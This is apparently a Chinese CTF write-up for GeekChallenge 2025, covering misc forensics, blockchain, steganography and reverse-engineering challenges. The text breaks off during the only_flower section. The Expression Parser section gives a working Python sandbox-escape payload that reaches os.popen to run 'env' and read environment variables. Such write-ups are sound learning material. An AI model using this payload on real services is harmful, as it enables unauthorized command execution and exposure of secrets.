---
title: GeekChallenge2025 Writeup
date: 2025-11-27 19:47:00
updated: 2025-11-27 19:47:00
slug: GeekChallenge2025-wp-Cha-god-molmol
author: bryobryo
categories: [competitions]
tags: [GeekChallenge, CTF]
toc: true
mathjax: true
---

原稿署名：Rekjo，来自 Cha_god_molmol。按原稿的题目分类与 Week 1 至 Week 4 顺序整理。

## Misc

### Week 1

#### Blockchain SignIn

**奇怪的交易(sepolia testnet)：0x208e0465ea757073d0ec6af9094e5404ef81a213970eb580fa6a28a3af4669d6**

后知后觉才反应过来是区块链，上来就挑了个没见过的……

喂给AI，在一个交易网站([TESTNET Sepolia (ETH) Blockchain Explorer](https://sepolia.etherscan.io/))上找到了这笔交易:

![GeekChallenge 原稿截图 1](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image1.png)

找到Input Data：0x5359437b773362335f67346d335f73743472747d

转ASCII码：**SYC{w3b3_g4m3_st4rt}**

拿下一血🥇🏆

#### HTTP

**管理员抓到一段可疑的流量，请从中还原被窃取的信息**

**附件：traffic.pcapng**

喂给AI了，秒出flag……

``` text
SYC{R_U_A_F0R3NS1C5_MASTER?}
```

思路是这样的：

WireShark 筛选出所有包含 pixel.gif 的 HTTP 请求：

``` text
http.request.uri contains "pixel.gif"
```

![GeekChallenge 原稿截图 2](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image2.png)

右键单击，跟踪TCP流：

``` text
GET /pixel.gif?d=U1lDe1JfVV9BXw%3D%3D&s=00&r=0eeox3ps HTTP/1.1
```

``` text
GET /pixel.gif?d=RjBSM05TMUM1&s=01&r=h20hlp0i HTTP/1.1
```

``` text
GET /pixel.gif?d=X01BU1RFUj99&s=02&r=lywbp18i HTTP/1.1
```

这三段是URL编码，先转成Base64: U1lDe1JfVV9BXw== RjBSM05TMUM1 X01BU1RFUj99

再变成ASCII码，依次得到：SYC{R_U_A\_ F0R3NS1C5 \_MASTER?}

拿下一血🥇🏆

#### 🗃️ 🗃️

**GSBP师傅在外出比赛结束后，打算到当地景点游览一番，他到了一个景点之后，感觉环境非常不错，让人心旷神怡，于是拍了张图片发到了社交媒体。你是一名小黑客，你能找到他现在在哪里吗\
flag为SYC{城市_景点名称}\
示例：SYC{成都市_武侯祠}**

**附件：osint.zip**

没见过，问豆包了，天坛

``` text
SYC{北京市_天坛公园}
```

#### Bite off picture

**只有我做misc的第一步是打开010吗**

**附件：wow.zip**

一开始用文件资源管理器打开的，都没提示输入密码，就是解压异常。

后来问AI了，用7z File Manager 确实需要密码。

用HxD打开wow.zip，找找发现最后多了东西：

50 4B 05 06 00 00 00 00 01 00 01 00 64 00 00 00 AF 49 20 00 00 00 3D 3D 67 63 79 56 32 64 79 56 32 64

在50 4B 05 06（ZIP 文件结束目录记录）之后还有数据，这些大概率就是密码了。

3D 3D 67 63 79 56 32 64 79 56 32 64 转ASCII码：==gcyV2dyV2d

这是一个倒过来的Base64。d2Vyd2Vycg==转ASCII码：werwerr

![GeekChallenge 原稿截图 3](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image3.jpeg)我还以为搞错了，结果一试还真是这个密码。🆗解压得到wow.png

![GeekChallenge 原稿截图 4](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image4.png)大概率是图片修改了宽度高度，检查一下果然如此：


```python
import struct
import zlib


def fix_png_crc(png_file):
    with open(png_file, 'rb') as f:
        data = bytearray(f.read())
    ihdr_start = data.find(b'IHDR')
    if ihdr_start == -1:
        print("未找到 IHDR 块")
        return False

    data_start = ihdr_start + 4
    width = struct.unpack('>I', data[data_start:data_start+4])[0]
    current_height = struct.unpack('>I', data[data_start+4:data_start+8])[0]
    rest_data = data[data_start+8:data_start+13]
    print(f"当前尺寸: {width} x {current_height}")
    print("搜索正确高度...")
    expected_crc = 0x512bd96f

    for height in range(1, 10000):
        new_ihdr_data = struct.pack('>I', width) + struct.pack('>I', height) + rest_data
        calculated_crc = zlib.crc32(b'IHDR' + new_ihdr_data) & 0xffffffff
        if calculated_crc == expected_crc:
            print(f"找到正确高度: {height}")
            data[data_start+4:data_start+8] = struct.pack('>I', height)
            with open('wow_fixed.png', 'wb') as f:
                f.write(data)
            print("修复完成！保存为 wow_fixed.png")
            return True

    print("未找到匹配的高度")
    return False


fix_png_crc('wow.png')
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:1074.0/793.6768000000001;margin:1rem 0"><img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image5.png" alt="GeekChallenge 原稿截图 5" style="position:absolute;max-width:none;width:100.0%;left:-0.0%;top:-8.356449375866852%" /></span>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image6.png" alt="GeekChallenge 原稿截图 6">
</details>

改一改就好啦


![GeekChallenge 原稿截图 7](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image7.jpeg)得到：

``` text
SYC{mi3c_13_really_fun!!!!!}
```

#### 1Z_Sign

**主网这笔交易交互池子的费率0x1d3040872d9c3d15d47323996926c2aa5c7b636fc7209f701301878dcf438598**

**请用SYC进行包裹结果，注意有百分比符号**

这个题有点不应该，不过毕竟是第二次做Blockchain，也能理解吧。

还是在那个区块链浏览器上，搜索到交易

一开始的误区是把交易费率当成了池子费率，当然结果不对

点击页面的log日志，查看pool fee：9900.再根据公式转成百分比：

9900/1000000\*100%，得到0.99%.

``` text
SYC{0.99%}
```

### Week 2

#### hidden

**Samsara：word的本质是什么？\
：叽里咕噜说什么呢不如去整点薯条**

**附件：hidden.docx**

docx的本质是压缩包，把后缀改成.zip解压


Word XML 中的隐藏文字片段：

```xml
</w:rPr>
<w:t>SYC{</w:t>
</w:r>
<w:proofErr w:type="spellStart"/>
<w:proofErr w:type="gramEnd"/>
<w:r w:rsidR="001C2046" w:rsidRPr="001C2046">
  <w:rPr>
    <w:rFonts w:hint="eastAsia"/>
    <w:vanish/>
  </w:rPr>
  <w:t>adsad</w:t>
</w:r>
<w:proofErr w:type="spellEnd"/>
</w:p>
<w:p w14:paraId="27A4E657" w14:textId="77777777" w:rsidR="001C2046" w:rsidRDefault="001C2046">
  <w:pPr>
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image8.png" alt="GeekChallenge 原稿截图 8">
</details>

在word/document.xml里面看到了SYC

以及一部分**SYC{adsad**

在doc里面看到了word.txt:

**flag2：MzYyZ2V5ZGd3dW5rZHdlZQ==**

解码得到**362geydgwunkdwee**

还有一个flag3.jpg，打不开。用HxD看看，发现文件头不对，加一个FF D8即可：

**sjdmd}**

``` text
SYC{adsad362geydgwunkdweesjdmd}
```

#### Dream

**小明昨晚梦见一个很奇怪的sepolia地址0xd8B361E50174c4Ae99E31dCdF10B353C961f9C43，于是他决定去看看。**

第二周上强度了，区块链及有关测试上了很多题555……

老规矩打开区块链浏览器搜索address进去看看

在Contract Creator看到了如下data:

0x6080604052348015600e575f80fd5b50600436106026575f3560e01c8063cf9a197d14602a575b5f80fd5b60306044565b604051603b9190607c565b60405180910390f35b5f77**535943**7b77336c63306d337430626c30636b636861316e7d805f5260205ff35b5f819050919050565b6076816066565b82525050565b5f602082019050608d5f830184606f565b9291505056fea2646970667358221220974b3f216c3631b694b1fb0452f8c8c6ab797a24697c62ebd80b250622b805e864736f6c63430008190033

不难发现535943（即SYC），开始转ASCII码：

``` text
SYC{w3lc0m3t0bl0ckcha1n}
```

这题做的很慢，一开始做hidden去了。

#### Expression Parser

**看起来只能解析 Python 表达式**

本题是环境题，打开网页。一个 Web 应用，允许Python 表达式并返回执行结果。话虽如此，尝试便知连print都不在，也就是说这只是个形式上的玩意，到底允许输入哪些还得看限制。

`"".__class__.__mro__[1].__subclasses__()` 看看哪些能用

吐出来的东西有点多。喂给AI找，发现了os.\_wrap_close。

读取flag,/flag都失败了，于是考虑一下环境变量

``` python
[c for c in "".__class__.__mro__[1].__subclasses__() if 'os._wrap_close' == c.__module__ + '.' + c.__name__][0].__init__.__globals__['popen']('env').read()
```

返回的东西又是一坨，不过可以扔到txt再查找SYC,于是便得：

``` text
SYC{decent_jail_breaker_019a3e6984d276cbabd5103eccf3a1ad}
```

拿下🥈🏆

### Week 3

#### gift

**他踏上了瓷砖上很滑他叫我别往前走我没听清一脚踏上去我俩跟玩花滑似的 不经意间抬头的时候发现伞全在我这边把我罩的严严实实的他弯腰把我环住半边袖子都是雪花 在街边路口买了一盒话梅他喂了俩颗进我嘴里 那一刻的感觉就是“我们不谈恋爱，我们私奔”**

**附件：gift.zip**

文件资源管理器解压失败，估计又加密了，7z解压果然要密码

HxD打开，不自觉看到最后，ZzFmdA==

Base64解码得到g1ft，解压成功

![GeekChallenge 原稿截图 9](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image9.jpeg)得到了watermark.bmp

bmp是一种图像文件,能储存高质量的数字图像

本来想丢给AI直接秒，结果发现没秒掉，常见如反色，对比度++，提取位都试过了

突然，盯着文件名想到了什么……watermark不是水印吗？！（啊败给英语了，这还真是个标准单词）

但是图片里并没有肉眼可见的水印啊……

尝试LSB，也失败了


```python
from PIL import Image
import numpy as np
import matplotlib.pyplot as plt

img = Image.open('watermark.bmp').convert('L')
arr = np.array(img)
fft = np.fft.fft2(arr)
fft_shift = np.fft.fftshift(fft)
magnitude_spectrum = 20 * np.log(np.abs(fft_shift))

plt.imsave('freq_domain.png', magnitude_spectrum, cmap='gray')
print("生成频域图像: freq_domain.png - 检查是否有异常模式")
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image10.png" alt="GeekChallenge 原稿截图 10">
</details>

考虑**频域水印（需用傅里叶变换）**

![GeekChallenge 原稿截图 11](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image11.png)得到……

拼接一下，**SYC{IT3_gift-f0r-you}**

没什么经验，第6个做出来的。

#### CRDT

**你找到了一份协同编辑器的操作日志。请还原收敛后的最终文档**


```python
import json

with open('新建 文本文档 (2).txt', 'r', encoding='utf-8') as f:
    content = f.read()
data = json.loads(content)

deleted_ids = set()
for op in data:
    if op['op'] == 'del':
        deleted_ids.add(op['id'])

inserts = {}
for op in data:
    if op['op'] == 'ins' and op['id'] not in deleted_ids:
        inserts[op['id']] = {'parent': op['parent'], 'ch': op['ch']}

children_map = {}
for id_, node in inserts.items():
    parent = node['parent']
    if parent not in children_map:
        children_map[parent] = []
    children_map[parent].append((id_, node['ch']))

for parent in children_map:
    children_map[parent].sort(key=lambda x: x[0])

document_chars = []


def dfs(parent_id):
    if parent_id not in children_map:
        return
    for child_id, ch in children_map[parent_id]:
        document_chars.append(ch)
        dfs(child_id)


dfs('HEAD')
final_text = ''.join(document_chars)
print('Final document:', final_text)
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image12.png" alt="GeekChallenge 原稿截图 12">
</details>

![GeekChallenge 原稿截图 13](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image13.png)附件的话直接点开，

得到**SYC{CRDT_RGA_CHALLENGE_IS_SO_EASY}**

### Week 4

#### monitoring

**听完deco27的monitoring后ivory连夜爆改了门上的猫眼。**

**附件：door.zip**

![GeekChallenge 原稿截图 14](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image14.png)![GeekChallenge 原稿截图 15](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image15.png)解压得到了1.png和2.png

GIMP,PS等工具试了滤镜操作都不行，只好上手了……

[QRazyBox - QR Code Analysis and Recovery Toolkit](https://merri.cx/qrazybox/)

仔细数一下，大概是27个方块，考虑到扭曲的丢失，应该是常见的29\*29大小。

先拼数据块，最后再选择**掩码图案 (Mask Pattern)**和**纠错等级 (Error Correction Level)**。注意，一个二维码的三个定位符必须保持一致的**Mask Pattern和Error Correction Level**。一共其实是4\*8=32中可能，从2.png逐一查看，可以确定模式是Error Correction Level: H

Mask Pattern : 2

拼了一个半小时，最终完成。

![GeekChallenge 原稿截图 16](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image16.png)![GeekChallenge 原稿截图 17](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image17.png)在editor模式下是看不到能扫的码的，要点击一下切换到decode mode。

扫描得到**SYC{shi_tte_ru_yo}**

没有想到简单办法，只拿到第五名

#### 4ak5ra

**flag中间没空格\
sakura因为喜欢藏东西所以被骂了一顿。后面我过去的时候他蹲在地上画圈圈，我上前看到他在圈里写了三个神秘字母：LSB**

**附件：4ak5ra.zip**

![GeekChallenge 原稿截图 18](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image18.jpeg)解压得到1.txt和4ak5ra.jpg。看题干有点被带偏了，以为是个简单的LSB隐写问题

![GeekChallenge 原稿截图 19](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image19.png)但是1.txt中有重要信息：

![GeekChallenge 原稿截图 20](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image20.jpeg)进一步提取隐藏的文件：**binwalk -e --run-as=root 4ak5ra.jpg**![GeekChallenge 原稿截图 21](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image21.png)

这里用的python提取![GeekChallenge 原稿截图 22](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image22.png)

得到**SYC{Im_waiting_for_Sakura_t0_become_a_top_pwn_master}**

#### describe_the_world

**后来发现，\
每一次回忆都让事物和其本身产生偏差，\
落笔写下语言更是只抽出骨架，\
用修辞和描写填充起的血肉和原本的身躯天差地别，\
被旁观者自己的牙齿咀嚼后又成了另一种滋味。\
\
到头来所有人只能拥有自己的感触，\
相互理解始终是困难的。\
时过境迁后自己亲历的一切都成了别人的故事。\
心口不一的你和我，真的能让思绪传递吗**

**附件：words.zip**

解压得到data.txt和unifont-17.0.03.otf

直接打开![GeekChallenge 原稿截图 23](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image23.png)notepad就会看到……

注意到一个关键信息，文件总字符数是1440000，显然是1200的平方

那么把文本用unifont字体安装后再排成1200行

本以为会得到一个二维码或者图案，但是并没有……什么信息也看不出

<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:254.0/397.4311;margin:1rem 0"><img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image24.png" alt="GeekChallenge 原稿截图 24" style="position:absolute;max-width:none;width:100.0%;left:-0.0%;top:-0.8979921299566139%" /></span>

```python
from collections import Counter

with open('data.txt', 'r', encoding='utf-8') as f:
    data = f.read().strip()

counter = Counter(data)
common_chars = counter.most_common()
for char, count in common_chars[:10]:
    print(f"U+{ord(char):04X} : {count} 次")

rare_chars = common_chars[-10:]
for char, count in rare_chars:
    print(f"稀有字符 U+{ord(char):04X} : {count} 次")
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image25.png" alt="GeekChallenge 原稿截图 25">
</details>

于是考虑新学的一个技能：词频分析


```python
from PIL import Image
import numpy as np

with open('data.txt', 'r', encoding='utf-8') as f:
    data = f.read().strip()

length = len(data)
w = 1200
h = length // w
rare_unicodes = [0x25E2, 0x25DB, 0x229E, 0x25CF, 0x23FA, 0x259F, 0x25D8, 0x2593, 0x2585, 0x2581]
img_array = np.zeros((h, w), dtype=np.uint8)
for y in range(h):
    for x in range(w):
        idx = y * w + x
        c = data[idx]
        if ord(c) in rare_unicodes:
            img_array[y, x] = 0
        else:
            img_array[y, x] = 255

img = Image.fromarray(img_array, mode='L')
img.save('rare_as_black.png')
img.show()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image26.png" alt="GeekChallenge 原稿截图 26">
</details>

可见词频差异巨大，思路应该没有问题。接下来就自然想到，多的是“黑”少的是“白”之类的，看能不能拼出一个二维码

![GeekChallenge 原稿截图 27](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image27.png)

如果你注意力不错，应该能注意到：

已经隐约出现了<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:1200.0/129.336;margin:1rem 0"><img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image27.png" alt="GeekChallenge 原稿截图 28" style="position:absolute;max-width:none;width:100.0%;left:-0.0%;top:-728.5488958990535%" /></span>SYC！


```python
from PIL import Image
import numpy as np
from collections import Counter

with open('data.txt', 'r', encoding='utf-8') as f:
    data = f.read().strip()

length = len(data)
w = 1200
h = length // w
counter = Counter(data)
threshold = 2000
black_chars = {ord(ch) for ch, cnt in counter.items() if cnt < threshold}
print(f"作为黑的字符数: {len(black_chars)}")

img_array = np.zeros((h, w), dtype=np.uint8)
for y in range(h):
    for x in range(w):
        idx = y * w + x
        if ord(data[idx]) in black_chars:
            img_array[y, x] = 0
        else:
            img_array[y, x] = 255

img = Image.fromarray(img_array, mode='L')
img.save('black_threshold_2000.png')
img.show()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image28.png" alt="GeekChallenge 原稿截图 29">
</details>

那为什么看的不够清楚呢？是因为只取了词频最高10位和最低10位进行分析啦，所以最后微调就行

参数2000自己调一下，基本上能看清楚

![GeekChallenge 原稿截图 30](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image29.png)

``` text
SYC{You_would_pause_that_light_for_me}
```

pause其实有点看不清，但是基本上能猜出来是这个词

第八个解出此题，还行还行

#### 问卷

[**https://wj.qq.com/s2/24940840/acfb/**](https://wj.qq.com/s2/24940840/acfb/)

``` text
SYC{Thank you for participating in this competition!}
```

## Reverse

### Week 1

#### encode

**我的stdio呢，算了，还是自己写吧**

**附件：encode**

做的很不容易啊……确实是第一次主要靠自己做出一个非签到的reverse吧。

一开始靠AI太多了，被误导了很久……还是要合理使用AI工具呀！

注意，这是一个macOS程序，也就意味着**动态调试不太可能了**。

打开IDA Pro。根据main函数的反编译代码，看到有一个v6异或加密得到v5；随后进行compare函数。

![GeekChallenge 原稿截图 31](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image30.png)

<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:864.0/646.0928799999999;margin:1rem 0"><img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image31.png" alt="GeekChallenge 原稿截图 32" style="position:absolute;max-width:none;width:100.0%;left:-0.0%;top:-0.915292550507599%" /></span>compare函数的反编译代码呢？比较关键的是下面的：

这个比较直白，学了C++基本上都能看懂。用base64_encode函数把v7进行处理，和字符串\_\_dst进行比较。这个常量是unk_100003EF1而来的，找到这个地址。

接下来一个个手动把字符数出来吧：

vBzX30Koxl3HpDaYaFJKhyB/1ckuVCnc4wZhrwUWeNuZkAxr+Qn5UaYbpvymmCrk

(deepseek这个家伙给我加成67个字符了，困扰我好久555……)

查看这个base64_encode函数。说实话这个名字干扰性有点强，加之这个题目名字又是encode，我一直以为把base64魔改了，反反复复让AI挑毛病……其实就是标准的base64编码。

<span class="wp-docx-crop" style="display:block;position:relative;overflow:hidden;width:100%;aspect-ratio:690.0/32.9954;margin:1rem 0"><img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image32.png" alt="GeekChallenge 原稿截图 33" style="position:absolute;max-width:none;width:100.0%;left:-0.0%;top:-15.168720488310491%" /></span>那另一个关键数据，encrypted_len，即异或加密的位数就很关键。点进去发现%4，不是一个常数；Ctrl+X查看交叉引用，发现在scanf函数写入。

![GeekChallenge 原稿截图 34](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image33.png)但是很崩溃的是，还要看enc函数……

当你看到enc_block的时候真的想……吐了。

反编译后喂给AI，这是一个TEA加密，是一种块密码。（密钥常量a可以点击读取）

确实是第一次见这个密码，AI解密也不是很成功，了解了一下解密步骤：

[tea 加密解密算法（面向ctf-reverse使用，光速学会tea逆向套路）\_tea加密-CSDN博客](https://blog.csdn.net/liKeQing1027520/article/details/141287289)

![GeekChallenge 原稿截图 35](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image34.png)


```python
import base64
import struct


def tea_decrypt_block(block, key_bytes):
    v6 = (block[0] << 24) | (block[1] << 16) | (block[2] << 8) | block[3]
    v5 = (block[4] << 24) | (block[5] << 16) | (block[6] << 8) | block[7]
    v7 = [0] * 4
    for i in range(4):
        v7[i] = (key_bytes[4*i] << 24) | (key_bytes[4*i+1] << 16) | (key_bytes[4*i+2] << 8) | key_bytes[4*i+3]
    v4 = (-1640531527 * 32) & 0xFFFFFFFF
    for j in range(32):
        v5 = (v5 - ((((v6 >> 5) ^ (v6 << 4)) + v6) ^ (v4 + v7[(v4 >> 11) & 3]))) & 0xFFFFFFFF
        v4 = (v4 + 1640531527) & 0xFFFFFFFF
        v6 = (v6 - ((((v5 >> 5) ^ (v5 << 4)) + v5) ^ (v4 + v7[v4 & 3]))) & 0xFFFFFFFF

    v6 = ((v6 >> 24) & 0xFF) | ((v6 >> 8) & 0xFF00) | ((v6 << 8) & 0xFF0000) | ((v6 << 24) & 0xFF000000)
    v5 = ((v5 >> 24) & 0xFF) | ((v5 >> 8) & 0xFF00) | ((v5 << 8) & 0xFF0000) | ((v5 << 24) & 0xFF000000)
    result = bytearray(8)
    result[0] = (v6 >> 24) & 0xFF
    result[1] = (v6 >> 16) & 0xFF
    result[2] = (v6 >> 8) & 0xFF
    result[3] = v6 & 0xFF
    result[4] = (v5 >> 24) & 0xFF
    result[5] = (v5 >> 16) & 0xFF
    result[6] = (v5 >> 8) & 0xFF
    result[7] = v5 & 0xFF
    return result


def remove_pkcs7_padding(data):
    if not data:
        return data
    pad_len = data[-1]
    if 0 < pad_len <= 8:
        if all(b == pad_len for b in data[-pad_len:]):
            return data[:-pad_len]
    return data


def fix_endianness(data):
    fixed = bytearray()
    for i in range(0, len(data), 4):
        if i + 4 <= len(data):
            fixed.extend([data[i+3], data[i+2], data[i+1], data[i]])
        else:
            fixed.extend(data[i:])
    return fixed


def main():
    encoded_str = "vBzX30Koxl3HpDaYaFJKhyB/lckuVCnc4wZhrwUWeNuZkAxr+Qn5UaYbpvymmCrk"
    key = b"geek2025reverse!"
    print("开始完整解密流程...")
    print(f"Base64字符串: {encoded_str}")
    print(f"字符串长度: {len(encoded_str)} 字符")
    try:
        decoded_bytes = base64.b64decode(encoded_str)
        print(f"Base64解码后: {len(decoded_bytes)} 字节")
        print(f"Base64解码结果 (hex): {decoded_bytes.hex()}")
        xor_data = bytearray([b ^ 0x5A for b in decoded_bytes])
        print(f"异或后结果 (hex): {xor_data.hex()}")
        tea_decrypted = bytearray()
        for i in range(0, len(xor_data), 8):
            if i + 8 <= len(xor_data):
                block = xor_data[i:i+8]
                dec_block = tea_decrypt_block(block, key)
                tea_decrypted.extend(dec_block)
        print(f"TEA解密后 (hex): {tea_decrypted.hex()}")
        fixed_endian = fix_endianness(tea_decrypted)
        flag = remove_pkcs7_padding(fixed_endian)
        print(f"内容: {flag}")
    except Exception as e:
        print(f"错误: {e}")
        import traceback
        traceback.print_exc()


if __name__ == '__main__':
    main()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image35.png" alt="GeekChallenge 原稿截图 36">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image36.png" alt="GeekChallenge 原稿截图 37">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image37.png" alt="GeekChallenge 原稿截图 38">
</details>

最后仿照blog的原理,写一个解密程序即可。注意溢出问题！（还是python吧，C++写太痛苦了）


``` text
SYC{St4nd4rd_Funct10n_N0t_4lw4ys_St4nd4rd}
```

#### QYQSの奇妙冒险

**QYQS熬夜打完比赛,一睁眼就穿越到了一个废土世界,在下水管道里,他捡到了一个奇妙的终端,可是为什么他也叫QYQS呢?\
(空格跳过时注意不要按多了哟QAQ)**

**附件：QYQSの奇妙冒险.exe, QYQSの奇妙冒险.pdb**

点开应用程序看看，提示输入管理员的验证码，这大概了得输入flag啊……

啥也别想了，打开IDA Pro再说。毕竟pdb文件我是第一次见，也不会打开……xs

看看main函数的反编译代码，流密码，但是密码QYQS已经给了；剩下的是个异或加密，密文已知，利用对称性即可解得，好吧这其实算个签到题？

``` text
SYC{I_@m_QyqS_r1GhT?}
```

#### ezR3st

**4ak5ra: Samsara怎么这么坏(小声)\
QYQS:为什么呢?（中声）\
K4per:Samsara怎么这么坏(超大声)\
sleep4r: 我得学习一下（思考）\
Samsara：何意味**

**附件：ezR3st.exe ezR3st.pdb**

老规矩，IDA走起~。打开就傻了吧……

问AI，发现是……Rust逆向问题，现在题干就非常好理解了。

坏坏的Samsara出了rust逆向，sleep4r提示需要学习一点rust基本知识。

![GeekChallenge 原稿截图 39](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image38.png)怎么说呢，也没有学很多吧，毕竟IDA反编译会变成C。但是确实反汇编很丑陋，至少函数名就是一坨……

![GeekChallenge 原稿截图 40](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image39.png)（bushi这是给人看的吗）这就是rust逆向的难点之一，IDA的难度变大了。

main函数还是能反编译的，函数指针v5指向sub_140002490函数，那再看看咯

![GeekChallenge 原稿截图 41](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image40.png)代码很长很长很长……实在是能力不够，先丢给AI了

![GeekChallenge 原稿截图 42](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image41.png)也不是完全无迹可寻，这两段就能看出，和![GeekChallenge 原稿截图 43](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image42.png)base64、base85编码有关。

这里AI分析有误，后续再说；关键是找到**硬编码数据**，也就是程序用来和输入的flag比较的字符串。

接下来就尝试了很久，因为对IDA Pro和x64dbg还不是很熟悉，尤其是下断点这一块……

最有用的家伙来了，IDA的流程图，以前完全没想过有这么大用！

![GeekChallenge 原稿截图 44](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image43.png)先回到程序最开始，再流程图视图Search字符串memcmp：

![GeekChallenge 原稿截图 45](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image44.png)这里的逻辑就很清楚了，关注几个寄存器就行了！rcx,rdx

在x64dbg里面，F2给memcmp下断点，很快获得了rcx的值（120字节），但是解码不对……

请思考一个问题，如果是先base85编码再base64解码，那还玩毛线啊？那么多字符不在base64字符表里……

所以只能是base85解码再base64解码。经过反复查看，字符表和RFC 1924一样。（中间的27h是十六进制数，即10进制的39，对应ASCII表的单引号，这种特殊字符被IDA以十六进制表示）发现解密正常；

使用rcx的值先base85解码再base64解码，可以得到我输入的fake flag:

``` text
SYC{aaaaaaaaaaaaaaaaa}
```

这表明rcx的值有问题。那最后调用rdx的值，成功了。

![GeekChallenge 原稿截图 46](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image45.png)

原图的 120 字节十六进制常量在右侧被截断，需从题目文件补齐 `hex_data`。

```python
import base64

hex_data = ...  # 原图可见前缀：3c41413b58414d3f2c5f403b545b7240374537373968383
binary_data = bytes.fromhex(hex_data)
print(f"数据长度: {len(binary_data)} 字节")
base85_decoded = base64.a85decode(binary_data)
print(f"Base85解码长度: {len(base85_decoded)} 字节")
print(f"Base85解码: {base85_decoded}")
flag = base64.b64decode(base85_decoded).decode()
print(f"Flag: {flag}")
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image46.png" alt="GeekChallenge 原稿截图 47">
</details>

3c41413b58414d3f2c5f403b545b7240374537373968383b733e276070743d3e336336415375484641534f74503c476b665f4134266750416c315d53

``` text
SYC{Ohjhhh_y0u_g3t_Ezzzzz3_Ru3t!@}
```

#### only_flower

**去年的花海只剩下一朵花了**

**附件：only_flower.exe**

扔进IDA傻眼了吧？

![GeekChallenge 原稿截图 48](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image47.png)这当然不是什么正常玩意儿，稍作查找发现本题的考点是“**花指令**”。

[CTF逆向Reverse 花指令介绍 and NSSCTF靶场入门题目复现_ctf逆向工程基础题-CSDN博客](https://blog.csdn.net/Sciurdae/article/details/133750478)

[花指令 - CTF Wiki](https://ctf-wiki.org/reverse/obfuscate/junk-code/)

![GeekChallenge 原稿截图 49](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image48.png)由于main函数从401602开始，那就跳转到反汇编看看怎么个事儿。

可以发现，40161F中出现了第一条花指令：自己跳自己。

![GeekChallenge 原稿截图 50](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image49.png)先看的那个blog，选中此行在Edit里面选择Patch program,点击Change byte，将前两个字节改成90 90（即nop nop）。

可以发现，下方若干行立即变成正常的汇编代码，并且40164E出现了新的花指令。

本题的花指令比较唯一，都是此类型的；将下面若干行花指令全部修改，本应得到正常代码。

![GeekChallenge 原稿截图 51](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image50.png)然而……

已经清理完所有的花指令，但是仍然有大段数据无法反汇编。查询Wiki，发现并不是一定要修改两个nop，它的例题中只改了一个字节。于是，抱着试试看的心态，重来了一遍……现在就全部正常了！(改两个可能导致对不齐)

